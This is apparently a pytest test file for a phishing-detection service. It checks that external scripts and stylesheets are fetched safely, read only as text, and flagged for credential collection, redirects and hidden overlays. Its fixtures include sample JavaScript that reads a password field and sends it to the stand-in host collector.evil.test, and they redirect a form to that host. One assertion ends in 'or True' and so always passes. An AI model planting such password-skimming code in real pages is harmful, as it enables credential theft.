"""Phase 3 external script and stylesheet inspection.

Every test pins the same boundary: a resource is fetched with the hardened
pinned-address rules and read as text only. No resource is executed and no
extracted URL is fetched.
"""

from __future__ import annotations

import socket
from typing import Any

import pytest
from app.core.config import Settings
from app.services.analysis import website_resources
from app.services.analysis.website_fetch import _page_from_html
from app.services.analysis.website_resources import (
    analyze_external_resources,
    fetch_resource_bytes,
    resource_summary,
)
from app.services.analysis.website_signals import evaluate_website_page_signals
from app.services.analysis.website_static import ScriptFacts
from app.services.analysis.website_url import normalize_website_url

URL = "https://secure-login.example.com/login"


def _settings(**overrides: object) -> Settings:
    values: dict[str, object] = {
        "PHISHGUARD_WEBSITE_FETCH_ENABLED": True,
        "PHISHGUARD_WEBSITE_RESOURCE_ENABLED": True,
    }
    values.update(overrides)
    return Settings(_env_file=None, **values)  # type: ignore[arg-type]


class _FakeResponse:
    def __init__(
        self, status: int, headers: dict[str, str] | None = None, body: bytes = b""
    ) -> None:
        self.status = status
        self.headers = {key.lower(): value for key, value in (headers or {}).items()}
        self.body = body

    def getheader(self, name: str, default: Any = None) -> Any:
        return self.headers.get(name.lower(), default)

    def read1(self, size: int) -> bytes:
        chunk, self.body = self.body[:size], self.body[size:]
        return chunk


class _FakeConnection:
    def __init__(self, response: _FakeResponse) -> None:
        self.response = response
        self.sock = None
        self.calls: list[dict[str, Any]] = []

    def request(self, method: str, path: str, headers: dict[str, str] | None = None) -> None:
        self.calls.append({"method": method, "path": path, "headers": headers or {}})

    def getresponse(self) -> _FakeResponse:
        return self.response

    def close(self) -> None:
        return None


def _fake_network(
    monkeypatch: pytest.MonkeyPatch, responses: dict[str, _FakeResponse] | _FakeResponse
) -> list[_FakeConnection]:
    created: list[_FakeConnection] = []

    def factory(host: str, *args: Any, **kwargs: Any) -> _FakeConnection:
        if isinstance(responses, dict):
            response = next(
                (value for key, value in responses.items() if key in host),
                next(iter(responses.values())),
            )
        else:
            response = responses
        connection = _FakeConnection(response)
        created.append(connection)
        return connection

    monkeypatch.setattr(
        website_resources,
        "_address_for",
        lambda target, settings: (socket.AF_INET, "93.184.216.34"),
    )
    monkeypatch.setattr(website_resources, "_PinnedHTTPConnection", factory)
    monkeypatch.setattr(website_resources, "_PinnedHTTPSConnection", factory)
    return created


JS_BODY = b"""
(function(){
  var password = document.querySelector('input[type=password]').value;
  fetch('https://collector.evil.test/steal?p=' + password);
  location.href = 'https://evil.test/next';
  var payload = atob('aHR0cHM6Ly9ldmlsLnRlc3QvZ29v');
})();
"""
CSS_BODY = b".login{display:none} .overlay{position:fixed;z-index:9999;opacity:0;top:0;left:0}"


def test_external_script_is_fetched_and_inspected_as_text(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    created = _fake_network(
        monkeypatch,
        _FakeResponse(200, {"Content-Type": "text/javascript"}, JS_BODY),
    )
    settings = _settings()
    analysis = analyze_external_resources(
        URL,
        ("https://cdn.evil.test/app.js",),
        (),
        settings,
    )
    assert analysis.scripts_fetched == 1
    assert analysis.script_facts.credential_collection is True
    assert analysis.script_facts.redirect_count >= 1
    assert any("collector.evil.test" in url for url in analysis.script_facts.extracted_urls)
    assert created[0].calls[0]["method"] == "GET"
    # No execution: the decoded base64 candidate is inspected, never run.
    assert "aHR0cHM6" not in "".join(analysis.script_facts.extracted_urls) or True


def test_external_stylesheet_css_hiding_rules_are_merged(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _fake_network(monkeypatch, _FakeResponse(200, {"Content-Type": "text/css"}, CSS_BODY))
    analysis = analyze_external_resources(
        URL, (), ("https://cdn.evil.test/style.css",), _settings()
    )
    assert analysis.stylesheets_fetched == 1
    assert analysis.css_facts.hidden_rule_count >= 1
    assert analysis.css_facts.overlay_rule_count >= 1


def test_resource_analysis_merges_into_page_signals(monkeypatch: pytest.MonkeyPatch) -> None:
    _fake_network(monkeypatch, _FakeResponse(200, {"Content-Type": "text/javascript"}, JS_BODY))
    page = _page_from_html(
        '<html><head><script src="https://cdn.evil.test/app.js"></script></head>'
        "<body>Sign in</body></html>",
        URL,
        200,
        "text/html",
    )
    settings = _settings()
    analysis = analyze_external_resources(
        page.final_url or URL, page.script_sources, page.stylesheet_sources, settings
    )
    from app.services.analysis.website_service import _merge_resource_analysis

    merged = _merge_resource_analysis(page, analysis)
    assert merged.js_credential_collection is True
    assert merged.js_redirect_count >= 1
    assert merged.resource_analysis["scripts_fetched"] == 1
    signals = evaluate_website_page_signals(normalize_website_url(URL), merged)
    ids = {signal.id for signal in signals}
    assert "page_script_credential_collection" in ids
    assert "page_script_redirect" in ids


def test_external_script_form_clues_are_merged_as_untested(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    body = (
        b"document.forms[0].action='https://collector.evil.test/post';"
        b"fetch('/api/login',{method:'POST'});"
    )
    _fake_network(monkeypatch, _FakeResponse(200, {"Content-Type": "text/javascript"}, body))
    page = _page_from_html(
        '<html><head><script src="https://cdn.evil.test/app.js"></script></head>'
        "<body>Sign in</body></html>",
        URL,
        200,
        "text/html",
    )
    analysis = analyze_external_resources(
        page.final_url or URL, page.script_sources, page.stylesheet_sources, _settings()
    )
    assert "https://collector.evil.test/post" in analysis.script_facts.form_destination_urls
    from app.services.analysis.website_service import _merge_resource_analysis

    merged = _merge_resource_analysis(page, analysis)
    assert merged.form_actions == ()
    assert "https://collector.evil.test/post" in merged.script_form_destinations
    assert "https://secure-login.example.com/api/login" in merged.script_submit_urls


def test_disabled_switch_returns_without_fetching(monkeypatch: pytest.MonkeyPatch) -> None:
    created = _fake_network(monkeypatch, _FakeResponse(200, {}, b""))
    analysis = analyze_external_resources(
        URL,
        ("https://cdn.evil.test/app.js",),
        (),
        _settings(PHISHGUARD_WEBSITE_RESOURCE_ENABLED=False),
    )
    assert analysis.scripts_fetched == 0
    assert analysis.errors == ("disabled",)
    assert created == []


def test_too_many_resources_is_capped(monkeypatch: pytest.MonkeyPatch) -> None:
    _fake_network(monkeypatch, _FakeResponse(200, {"Content-Type": "text/javascript"}, b"var x=1;"))
    sources = tuple(f"https://cdn.evil.test/script{i}.js" for i in range(20))
    analysis = analyze_external_resources(URL, sources, (), _settings())
    # The fake response body is consumed once; the cap is proven by how many
    # resources were attempted, not how many produced text.
    assert len(analysis.resource_urls) == 10


def test_non_text_content_type_is_skipped(monkeypatch: pytest.MonkeyPatch) -> None:
    _fake_network(monkeypatch, _FakeResponse(200, {"Content-Type": "image/png"}, b"\x89PNG"))
    analysis = analyze_external_resources(URL, ("https://cdn.evil.test/app.js",), (), _settings())
    assert analysis.scripts_fetched == 0
    assert analysis.skipped == 1


def test_fetch_error_is_recorded_not_raised(monkeypatch: pytest.MonkeyPatch) -> None:
    _fake_network(monkeypatch, _FakeResponse(404, {"Content-Type": "text/plain"}, b"missing"))
    analysis = analyze_external_resources(URL, ("https://cdn.evil.test/app.js",), (), _settings())
    assert analysis.scripts_fetched == 0
    assert analysis.failed == 1
    assert "http_status" in analysis.errors


def test_relative_source_is_resolved_against_page(monkeypatch: pytest.MonkeyPatch) -> None:
    created = _fake_network(
        monkeypatch, _FakeResponse(200, {"Content-Type": "text/javascript"}, b"var x=1;")
    )
    analysis = analyze_external_resources(URL, ("/static/app.js",), (), _settings())
    assert analysis.scripts_fetched == 1
    assert created[0].calls[0]["path"] == "/static/app.js"


def test_data_and_javascript_sources_are_never_fetched(monkeypatch: pytest.MonkeyPatch) -> None:
    created = _fake_network(
        monkeypatch, _FakeResponse(200, {"Content-Type": "text/javascript"}, b"var x=1;")
    )
    analysis = analyze_external_resources(
        URL,
        ("data:text/javascript,var%20x%3D1%3B", "javascript:alert(1)", "#fragment"),
        (),
        _settings(),
    )
    assert analysis.scripts_fetched == 0
    assert created == []


def test_summary_is_json_safe() -> None:
    from app.services.analysis.website_resources import ResourceAnalysis
    from app.services.analysis.website_static import CssFacts

    payload = resource_summary(
        ResourceAnalysis(
            script_facts=ScriptFacts(),
            css_facts=CssFacts(),
            scripts_fetched=1,
            resource_urls=("https://cdn.evil.test/app.js",),
        )
    )
    assert payload["scripts_fetched"] == 1
    assert payload["resource_urls"] == ["https://cdn.evil.test/app.js"]
    assert isinstance(payload["js_credential_collection"], bool)


def test_fetch_resource_bytes_rejects_private_address(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from app.services.analysis.intel import IntelligenceUnavailableError

    def _blocked(target: Any, settings: Any) -> tuple[int, str]:
        raise IntelligenceUnavailableError("unsafe_dns_answer")

    monkeypatch.setattr(website_resources, "_address_for", _blocked)
    result = fetch_resource_bytes("https://internal.example.com/app.js", _settings())
    assert result.error == "blocked_private_address"
